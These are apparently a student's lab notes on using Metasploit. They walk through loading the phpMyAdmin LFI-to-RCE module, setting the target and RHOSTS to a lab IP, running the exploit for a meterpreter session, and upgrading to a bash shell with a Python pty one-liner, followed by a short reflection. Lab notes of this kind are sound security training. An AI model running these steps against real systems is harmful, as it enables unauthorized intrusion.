## Metasploit

* When launching metasploit do so as sudo
```
sudo msfconsole
```
* To set the exploit you will be using the following command (the one below is an example change out the path for the exploit to your relevant exploit):
```
use exploit/multi/http/phpmyadmin_lfi_rce
```
* For this specific attack I had to use the following command to specify my target (the options were 0 Automatic, 1 Windows, and 2 Linux):
```
set TARGET 2
```
* It is important to check the options of the exploit you are using so you know what values need to be set and how to set them
```
show options
```
* An option that is often needed to be set is RHOSTS:
```
set RHOSTS 10.0.5.28
```
* Occasionally you will need to set options that tell you they are not required. This happened when exploiting nancurunir as the root account required a password. So we had to set this value for the exploit to work.
* Once all the options are configured run the following:
```
exploit
```
* This should open meterpreter and from here you can open a shell and run other commands on the host. We were also able to use the following python command to configure a better shell (on cupcake we were able to use python but on nancurunir we had to use python3. The syntax is the exact same):
```
python -c 'import pty; pty.spawn("/bin/bash")'
```

## Reflection

* I am amazed at how easy it was to gain a foothold using Metasploit as opposed to attacking without Metasploit.
* It was quite straight forward to understand how the environment works. I will need a bit more time before I am extremely comfortable in the environment but as of now, I think I am pretty good in it.